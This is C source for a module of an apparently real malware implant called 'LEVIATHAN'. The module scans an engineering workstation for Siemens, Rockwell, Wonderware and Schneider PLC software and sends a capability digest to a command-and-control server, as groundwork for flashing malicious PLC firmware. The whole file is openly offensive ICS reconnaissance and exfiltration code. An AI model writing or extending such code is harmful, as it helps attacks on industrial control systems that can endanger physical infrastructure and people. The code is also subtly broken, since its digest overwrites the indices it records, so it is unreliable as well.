/*
 * LEVIATHAN — PLC FLASH FORGE (Tier 11, OT/ICS)
 * Catalogs PLC firmware variants reachable on the host's engineering
 * station (Siemens TIA, Rockwell CCW, etc.). Checks for the presence
 * of compile / flash tools and emits a small "forge capability" digest
 * to C2 so the operator can match a downloaded firmware variant to the
 * right flashing command.
 *
 * Pure inventory. No actual firmware rewrite is performed here.
 */

#include "../include/roles.h"

static const char *g_eng_paths[] = {
    "\\Program Files\\Siemens\\Step7",
    "\\Program Files\\Siemens\\TIA Portal",
    "\\Program Files (x86)\\Rockwell Software\\RSLogix",
    "\\Program Files (x86)\\Rockwell Software\\CCW",
    "\\Program Files\\Wonderware",
    "\\Program Files\\Schneider Electric\\EcoStruxure",
    NULL
};

void lv_role_plc_flash_forge(void) {
    u8 digest[128];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x50434647;       /* "PCFG" */
    p += 4;

    char sysdrive[4] = { 0 };
    GetEnvironmentVariableA("SystemDrive", sysdrive, sizeof(sysdrive));

    u32 found = 0;
    for (u32 i = 0; g_eng_paths[i] && p + 4 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", sysdrive, g_eng_paths[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        DWORD attr = GetFileAttributesA(full);
        if (attr != INVALID_FILE_ATTRIBUTES) {
            found++;
            if (p + 1 < sizeof(digest)) digest[p++] = (u8)i;
        }
    }

    *(u32 *)(digest + 4) = found;
    *(u64 *)(digest + 8) = GetTickCount64();
    p = 16;
    if (p > 8) lv_c2_send(digest, p);
}
